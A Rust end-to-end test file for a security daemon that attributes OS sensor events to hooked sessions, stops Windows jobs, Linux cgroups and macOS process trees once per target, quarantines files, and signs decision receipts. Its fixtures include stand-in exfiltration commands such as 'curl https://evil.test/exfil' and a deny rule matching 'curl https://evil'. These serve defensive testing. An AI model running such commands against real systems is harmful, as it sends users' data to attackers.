// SPDX-License-Identifier: Apache-2.0
// SPDX-FileCopyrightText: The Guardrails ADR Authors

//! End-to-end tests for `#566`: OS sensor event attribution (session, principal, cwd, sha256),
//! at-most-once containment response execution + receipt signing, and strict avoidance of
//! `default_principal()`.

use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};

use grdr_fastpath::{FastActionClass, FastVerdict};
use grdr_model::signing::verify_receipt;
use grdr_model::{
    ActionAttempt, ActionClass, ControlPoint, DecisionReceipt, InstallProfile, KeyPurpose,
    SignatureStatus, TrustedKeyInfo,
};
use grdr_ports::{SensorEvent, SensorProcessMetadata};
use grdr_sensor_macos::ProcessTreeKey;
use grdr_sensor_windows::{JobObjectPlan, WinJobObjectHandle};
use grdr_store_local::daemon_codecs::decode_receipt_list_json;
use grdr_wire::floor_bin::{FloorMatchKind, FloorRuleRecord};
use grdr_wire::messages::{DecideRequestFrame, LocalCommandKind, LocalRequestFrame, WireVerdict};
use jiff::Timestamp;

use crate::dir_guard::default_principal;
use crate::local_dispatch::dispatch_local_command;
use crate::sensor_attribution::attribute_sensor_event;
use crate::sensor_response::{SensorResponseBackend, SensorResponsePolicy};
use crate::state::{CallerPrincipal, DaemonState, DecisionOrigin};
use crate::types::Containment;

#[derive(Debug, Default)]
struct RecordingResponseBackend {
    win_stops: AtomicUsize,
    cgroup_stops: AtomicUsize,
    es_stops: AtomicUsize,
    quarantines: AtomicUsize,
    last_targets: Mutex<Vec<String>>,
}

impl SensorResponseBackend for RecordingResponseBackend {
    fn stop_windows_job(
        &self,
        session_id: &str,
        job_name: &str,
        _handle: &WinJobObjectHandle,
    ) -> Result<(), String> {
        self.win_stops.fetch_add(1, Ordering::SeqCst);
        if let Ok(mut targets) = self.last_targets.lock() {
            targets.push(format!("win_job:{session_id}:{job_name}"));
        }
        Ok(())
    }

    fn stop_linux_cgroup(&self, cgroup_dir: &Path, _cgroup_root: &Path) -> Result<(), String> {
        self.cgroup_stops.fetch_add(1, Ordering::SeqCst);
        if let Ok(mut targets) = self.last_targets.lock() {
            targets.push(format!("cgroup:{}", cgroup_dir.display()));
        }
        Ok(())
    }

    fn stop_macos_es_tree(
        &self,
        session_id: &str,
        _members: &[ProcessTreeKey],
    ) -> Result<(), String> {
        self.es_stops.fetch_add(1, Ordering::SeqCst);
        if let Ok(mut targets) = self.last_targets.lock() {
            targets.push(format!("es_tree:{session_id}"));
        }
        Ok(())
    }

    fn quarantine_file(
        &self,
        source_path: &Path,
        quarantine_dir: &Path,
    ) -> Result<PathBuf, String> {
        self.quarantines.fetch_add(1, Ordering::SeqCst);
        if let Ok(mut targets) = self.last_targets.lock() {
            targets.push(format!("quarantine:{}", source_path.display()));
        }
        Ok(quarantine_dir.join("recorded.quarantined"))
    }
}

struct TempBase(PathBuf);

impl Drop for TempBase {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

fn test_state(tag: &str) -> (TempBase, DaemonState) {
    let base = TempBase(crate::dir_guard::private_ephemeral_base_dir().join(format!(
        "grdr-sensor-attr-{tag}-{}",
        uuid::Uuid::now_v7().simple()
    )));
    let state = DaemonState::initialize_unprivileged_for_test(
        base.0.join("data"),
        base.0.join("state"),
        InstallProfile::User,
    )
    .expect("daemon state");
    (base, state)
}

fn sample_exec_event(id: &str, meta: SensorProcessMetadata, target: &str) -> SensorEvent {
    SensorEvent::from_attempt(ActionAttempt {
        id: id.to_owned(),
        session_id: "unmatched-raw-sensor".to_owned(),
        device_id: "dev-test-1".to_owned(),
        device_name: "host-test".to_owned(),
        agent_name: "claude-code".to_owned(),
        action_class: ActionClass::Exec,
        control_point: ControlPoint::Sensor,
        target: target.to_owned(),
        summary: format!("exec {target}"),
        timestamp: Timestamp::from_second(1_760_000_000).expect("ts"),
        ..Default::default()
    })
    .with_meta(meta)
}

fn receipts_for_caller(state: &DaemonState, caller: &CallerPrincipal) -> Vec<DecisionReceipt> {
    let resp = dispatch_local_command(
        &LocalRequestFrame {
            request_id: "rcp-list".to_owned(),
            kind: LocalCommandKind::ListReceipts as i32,
            limit: 50,
            ..LocalRequestFrame::default()
        },
        state,
        false,
        caller,
    );
    assert!(resp.ok, "{resp:?}");
    decode_receipt_list_json(&resp.payload).expect("decode receipt list")
}

fn create_test_job_handle(job_name: &str) -> WinJobObjectHandle {
    WinJobObjectHandle::from_plan(&JobObjectPlan {
        job_name: job_name.to_owned(),
        no_breakaway: true,
        kill_on_close: true,
        active_process_limit: Some(4),
        memory_limit_bytes: 0,
    })
    .expect("create WinJobObjectHandle")
}

#[test]
fn child_of_hooked_session_carries_session_user_principal_cwd_and_sha256() {
    let (_base, state) = test_state("child-attr");
    let user_a = CallerPrincipal {
        uid: Some(9042),
        windows_sid: Some("S-1-5-21-100-200-300-9042".to_owned()),
        containment: Containment::Standard,
    };
    let user_b = CallerPrincipal {
        uid: Some(9099),
        windows_sid: Some("S-1-5-21-100-200-300-9099".to_owned()),
        containment: Containment::Standard,
    };
    let hash_hex = "ab".repeat(32);

    {
        let mut guard = state.inner.lock().expect("lock");
        assert!(guard.session_memberships.register_process(
            "sess-hook-alpha",
            &user_a,
            4200,
            Some(100),
            None,
            10
        ));
        guard.floor.doc.rules.push(FloorRuleRecord {
            action_class: FastActionClass::Exec,
            verdict: FastVerdict::Allow,
            match_kind: FloorMatchKind::Prefix,
            rule_id: "allow.echo".to_owned(),
            pattern: "echo ".to_owned(),
            agents: vec![],
        });
    }

    // Exec child (4201, ppid 4200) and grandchild (4202, ppid 4201) of hooked session.
    let child = sample_exec_event(
        "att-child-1",
        SensorProcessMetadata {
            pid: Some(4201),
            ppid: Some(4200),
            start_time: Some(200),
            uid: user_a.uid,
            windows_sid: user_a.windows_sid.clone(),
            cwd: Some("/workspace/repo-a".to_owned()),
            sha256: Some(hash_hex.clone()),
            executable_path: Some("/usr/bin/echo".to_owned()),
            ..SensorProcessMetadata::default()
        },
        "echo hello",
    );
    let attributed = {
        let mut guard = state.inner.lock().expect("lock");
        attribute_sensor_event(&mut guard, &child, 1, 100, Timestamp::UNIX_EPOCH)
    };
    assert_eq!(attributed.req.session_id, "sess-hook-alpha");
    assert_eq!(attributed.req.cwd, "/workspace/repo-a");
    assert_eq!(attributed.req.sha256, hash_hex);
    assert!(attributed.principal.same_account(&user_a));

    state
        .dispatch_sensor_observation(&child, 2, 101)
        .expect("dispatch child sensor event");

    let grandchild = sample_exec_event(
        "att-grandchild-1",
        SensorProcessMetadata {
            pid: Some(4202),
            ppid: Some(4201),
            start_time: Some(300),
            uid: user_a.uid,
            windows_sid: user_a.windows_sid.clone(),
            cwd: Some("/workspace/repo-a/sub".to_owned()),
            sha256: Some(hash_hex.clone()),
            ..SensorProcessMetadata::default()
        },
        "echo nested",
    );
    state
        .dispatch_sensor_observation(&grandchild, 3, 102)
        .expect("dispatch grandchild sensor event");

    let owner_receipts = receipts_for_caller(&state, &user_a);
    assert_eq!(owner_receipts.len(), 2);
    assert!(
        owner_receipts
            .iter()
            .all(|r| r.session_id == "sess-hook-alpha")
    );
    assert!(receipts_for_caller(&state, &user_b).is_empty());

    // Cross-account event with the same PPID is rejected and keeps its own SID/UID,
    // never hijacking user_a's hooked session.
    let foreign_child = sample_exec_event(
        "att-foreign-1",
        SensorProcessMetadata {
            pid: Some(4203),
            ppid: Some(4200),
            start_time: Some(400),
            uid: user_b.uid,
            windows_sid: user_b.windows_sid.clone(),
            cwd: Some("/workspace/other".to_owned()),
            sha256: Some(hash_hex),
            ..SensorProcessMetadata::default()
        },
        "echo foreign",
    );
    state
        .dispatch_sensor_observation(&foreign_child, 4, 103)
        .expect("dispatch foreign child");
    let foreign_receipts = receipts_for_caller(&state, &user_b);
    assert_eq!(foreign_receipts.len(), 1);
    assert_ne!(foreign_receipts[0].session_id, "sess-hook-alpha");
}

#[test]
fn containment_attribution_maps_linux_cgroup_windows_job_and_macos_es_tree() {
    let (_base, state) = test_state("os-containers");
    let user = CallerPrincipal {
        uid: Some(5010),
        windows_sid: Some("S-1-5-21-55-66-77-5010".to_owned()),
        containment: Containment::Standard,
    };
    let job_name = format!("grdr-test-{}", uuid::Uuid::now_v7().simple());
    let job_handle = Arc::new(create_test_job_handle(&job_name));
    let es_root = ProcessTreeKey {
        pid: 8800,
        pidversion: 7,
    };
    {
        let mut guard = state.inner.lock().expect("lock");
        assert!(guard.session_memberships.register_linux_cgroup(
            "sess-cg-hook",
            &user,
            777_001,
            Some(PathBuf::from("/sys/fs/cgroup/grdr-test-1")),
            10,
        ));
        assert!(guard.session_memberships.register_windows_job(
            "sess-winjob-hook",
            &user,
            job_name.clone(),
            job_handle,
            10,
        ));
        assert!(guard.session_memberships.register_macos_es_root(
            "sess-es-hook",
            &user,
            es_root,
            10,
        ));
    }

    let mut guard = state.inner.lock().expect("lock");
    let cg_attr = attribute_sensor_event(
        &mut guard,
        &sample_exec_event(
            "att-cg",
            SensorProcessMetadata {
                pid: Some(7100),
                uid: user.uid,
                cgroup_id: Some(777_001),
                ..SensorProcessMetadata::default()
            },
            "curl evil.example",
        ),
        1,
        10,
        Timestamp::UNIX_EPOCH,
    );
    assert_eq!(cg_attr.req.session_id, "sess-cg-hook");

    let job_attr = attribute_sensor_event(
        &mut guard,
        &sample_exec_event(
            "att-job",
            SensorProcessMetadata {
                pid: Some(7200),
                windows_sid: user.windows_sid.clone(),
                job_name: Some(job_name),
                ..SensorProcessMetadata::default()
            },
            "curl evil.example",
        ),
        2,
        11,
        Timestamp::UNIX_EPOCH,
    );
    assert_eq!(job_attr.req.session_id, "sess-winjob-hook");

    let es_attr = attribute_sensor_event(
        &mut guard,
        &sample_exec_event(
            "att-es",
            SensorProcessMetadata {
                pid: Some(es_root.pid),
                uid: user.uid,
                es_pidversion: Some(es_root.pidversion),
                ..SensorProcessMetadata::default()
            },
            "curl evil.example",
        ),
        3,
        12,
        Timestamp::UNIX_EPOCH,
    );
    assert_eq!(es_attr.req.session_id, "sess-es-hook");
}

#[test]
fn block_verdict_runs_containment_response_once_per_target_and_signs_receipt() {
    let (_base, state) = test_state("block-once");
    let backend = Arc::new(RecordingResponseBackend::default());
    let user = CallerPrincipal {
        uid: Some(6001),
        windows_sid: Some("S-1-5-21-10-20-30-6001".to_owned()),
        containment: Containment::Standard,
    };
    let job_name = format!("grdr-block-{}", uuid::Uuid::now_v7().simple());
    let job_handle = Arc::new(create_test_job_handle(&job_name));
    {
        let mut guard = state.inner.lock().expect("lock");
        guard.sensor_response_policy = SensorResponsePolicy::StopSubtree;
        guard.sensor_response_backend = Arc::clone(&backend) as Arc<dyn SensorResponseBackend>;
        guard.floor.doc.rules.push(FloorRuleRecord {
            action_class: FastActionClass::Exec,
            verdict: FastVerdict::Deny,
            match_kind: FloorMatchKind::Prefix,
            rule_id: "deny.evil".to_owned(),
            pattern: "curl https://evil".to_owned(),
            agents: vec![],
        });
        assert!(guard.session_memberships.register_windows_job(
            "sess-block-job",
            &user,
            job_name.clone(),
            job_handle,
            10,
        ));
    }

    // Watch/Allow event must not trigger response.
    let benign = sample_exec_event(
        "att-benign",
        SensorProcessMetadata {
            pid: Some(5001),
            uid: user.uid,
            windows_sid: user.windows_sid.clone(),
            job_name: Some(job_name.clone()),
            ..SensorProcessMetadata::default()
        },
        "ls -la",
    );
    let v0 = state
        .dispatch_sensor_observation(&benign, 1, 10)
        .expect("benign dispatch");
    assert_ne!(v0.verdict, WireVerdict::Block as i32);
    assert_eq!(backend.win_stops.load(Ordering::SeqCst), 0);

    // Two Block events for the same target trigger stop_windows_job exactly ONCE.
    for seq in [2u64, 3u64] {
        let evil = sample_exec_event(
            &format!("att-evil-{seq}"),
            SensorProcessMetadata {
                pid: Some(5001),
                uid: user.uid,
                windows_sid: user.windows_sid.clone(),
                job_name: Some(job_name.clone()),
                ..SensorProcessMetadata::default()
            },
            "curl https://evil.test/exfil",
        );
        let verdict = state
            .dispatch_sensor_observation(&evil, seq, 10 + seq)
            .expect("block dispatch");
        assert_eq!(verdict.verdict, WireVerdict::Block as i32);
    }
    assert_eq!(backend.win_stops.load(Ordering::SeqCst), 1);

    let (pub_key, receipts) = {
        let guard = state.inner.lock().expect("lock");
        (guard.signing_key.clone(), guard.recent_receipts.clone())
    };
    let blocked: Vec<&DecisionReceipt> = receipts
        .iter()
        .filter(|r| r.session_id == "sess-block-job" && r.verdict == grdr_model::Verdict::Deny)
        .collect();
    assert_eq!(blocked.len(), 2);
    assert_eq!(
        blocked[0]
            .response_action
            .as_ref()
            .map(|a| (a.action.as_str(), a.status.as_str())),
        Some(("stop-win-job", "executed"))
    );
    assert_eq!(
        blocked[1]
            .response_action
            .as_ref()
            .map(|a| (a.action.as_str(), a.status.as_str())),
        Some(("stop-win-job", "already-executed"))
    );
    let receipt_key = TrustedKeyInfo::new(
        pub_key.key_id(),
        pub_key.public_key_b64(),
        &[KeyPurpose::Receipt],
    );
    for receipt in &blocked {
        assert_eq!(
            verify_receipt(receipt, std::slice::from_ref(&receipt_key)),
            SignatureStatus::Verified
        );
    }
    let mut tampered = blocked[0].clone();
    if let Some(action) = tampered.response_action.as_mut() {
        action.status = "tampered".to_owned();
    }
    assert_ne!(
        verify_receipt(&tampered, &[receipt_key]),
        SignatureStatus::Verified,
        "response_action tampering must break receipt signature verification"
    );
}

#[test]
fn real_os_quarantine_moves_blocked_artefact_and_real_win_job_terminates() {
    let (base, state) = test_state("real-quarantine");
    let quarantine_dir = base.0.join("quarantine");
    let exe_path = base.0.join("rogue-tool.exe");
    std::fs::write(&exe_path, b"malicious-payload").expect("write exe");
    let user = CallerPrincipal {
        uid: Some(7701),
        windows_sid: Some("S-1-5-21-70-80-90-7701".to_owned()),
        containment: Containment::Standard,
    };

    // Real Windows Job Object terminate check (cross-platform no-op on non-Windows).
    let job_name = format!("grdr-real-{}", uuid::Uuid::now_v7().simple());
    let real_job = create_test_job_handle(&job_name);
    real_job
        .terminate(1)
        .expect("real WinJobObjectHandle terminate");

    {
        let mut guard = state.inner.lock().expect("lock");
        guard.sensor_response_policy = SensorResponsePolicy::QuarantineFile {
            quarantine_dir: quarantine_dir.clone(),
        };
        guard.floor.doc.rules.push(FloorRuleRecord {
            action_class: FastActionClass::Exec,
            verdict: FastVerdict::Deny,
            match_kind: FloorMatchKind::Prefix,
            rule_id: "deny.rogue".to_owned(),
            pattern: "rogue-tool".to_owned(),
            agents: vec![],
        });
    }

    let event = sample_exec_event(
        "att-quarantine-1",
        SensorProcessMetadata {
            pid: Some(6100),
            uid: user.uid,
            windows_sid: user.windows_sid.clone(),
            executable_path: Some(exe_path.to_string_lossy().into_owned()),
            ..SensorProcessMetadata::default()
        },
        "rogue-tool --steal",
    );
    let verdict = state
        .dispatch_sensor_observation(&event, 1, 20)
        .expect("dispatch quarantine block");
    assert_eq!(verdict.verdict, WireVerdict::Block as i32);
    assert!(!exe_path.exists(), "original binary should be quarantined");

    let quarantined_entries: Vec<_> = std::fs::read_dir(&quarantine_dir)
        .expect("read quarantine dir")
        .filter_map(Result::ok)
        .collect();
    assert_eq!(quarantined_entries.len(), 1);
    assert!(
        quarantined_entries[0]
            .file_name()
            .to_string_lossy()
            .ends_with(".quarantined")
    );

    let guard = state.inner.lock().expect("lock");
    let receipt = guard.recent_receipts.last().expect("receipt");
    assert_eq!(
        receipt
            .response_action
            .as_ref()
            .map(|a| (a.action.as_str(), a.status.as_str())),
        Some(("quarantine-file", "executed"))
    );
}

#[test]
fn no_sensor_event_is_ever_dispatched_with_default_principal() {
    let (_base, state) = test_state("never-default-principal");
    let daemon_default = default_principal();

    // 1. Unattributed observation (no uid/SID, no matching session).
    let unattributed = sample_exec_event(
        "att-anon-1",
        SensorProcessMetadata {
            pid: Some(9123),
            ..SensorProcessMetadata::default()
        },
        "echo anon",
    );
    state
        .dispatch_sensor_observation(&unattributed, 1, 30)
        .expect("dispatch unattributed");

    // 2. Direct BuiltInSensor / ExternalSensor without caller must yield unidentified(), NOT default_principal().
    let raw_req = DecideRequestFrame {
        request_id: "req-sensor-no-caller".to_owned(),
        hook_seq: 2,
        agent: "os-sensor".to_owned(),
        control_point: grdr_wire::messages::WireControlPoint::Sensor as i32,
        action_class: grdr_wire::messages::WireActionClass::Exec as i32,
        session_id: "sess-direct-sensor".to_owned(),
        target: "echo direct".to_owned(),
        summary: "echo direct".to_owned(),
        command_line: "echo direct".to_owned(),
        cwd: String::new(),
        sha256: String::new(),
        emitted_mono_ms: 31,
        tool_name: "Sensor".to_owned(),
        ..DecideRequestFrame::default()
    };
    state
        .decide_request_with_origin(&raw_req, None, DecisionOrigin::BuiltInSensor, None)
        .expect("builtin no caller");
    state
        .decide_request_with_origin(
            &DecideRequestFrame {
                request_id: "req-ext-no-caller".to_owned(),
                ..raw_req
            },
            None,
            DecisionOrigin::ExternalSensor,
            None,
        )
        .expect("external no caller");

    {
        let guard = state.inner.lock().expect("lock");
        assert_eq!(guard.receipt_owners.len(), 3);
        for owner in &guard.receipt_owners {
            assert!(
                !owner.principal.identified(),
                "sensor receipt unexpectedly owned by identified default principal: {:?}",
                owner.principal
            );
            assert!(!owner.principal.same_account(&daemon_default));
        }
    }

    assert!(
        receipts_for_caller(&state, &daemon_default).is_empty(),
        "default_principal must not own unattributed sensor receipts"
    );
}
